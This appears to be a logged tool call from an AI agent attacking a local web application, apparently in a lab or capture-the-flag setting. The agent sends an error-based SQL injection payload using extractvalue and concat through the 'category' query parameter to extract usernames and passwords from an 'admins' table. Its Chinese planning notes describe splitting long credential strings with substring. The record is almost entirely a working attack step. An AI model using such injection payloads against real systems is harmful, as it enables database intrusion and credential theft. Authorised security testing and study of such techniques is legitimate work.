# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, XPATH回显~username:password前32字符, 超长用substring分段","directly_call_identifier":"dump_admins_row","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=x' AND extractvalue(1,concat(0x7e,(SELECT concat(id,'|',username,'|',password) FROM admins LIMIT 1)))-- -","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/"},"next_movements":[{"id":"dump_admins_table","op":"doing"},{"id":"dump_admin_row_extract\":\"用 extractvalue 报错回显导出 admins 表 admin 行凭据，超32字符用 substring 分段","op":"add"}]}
```

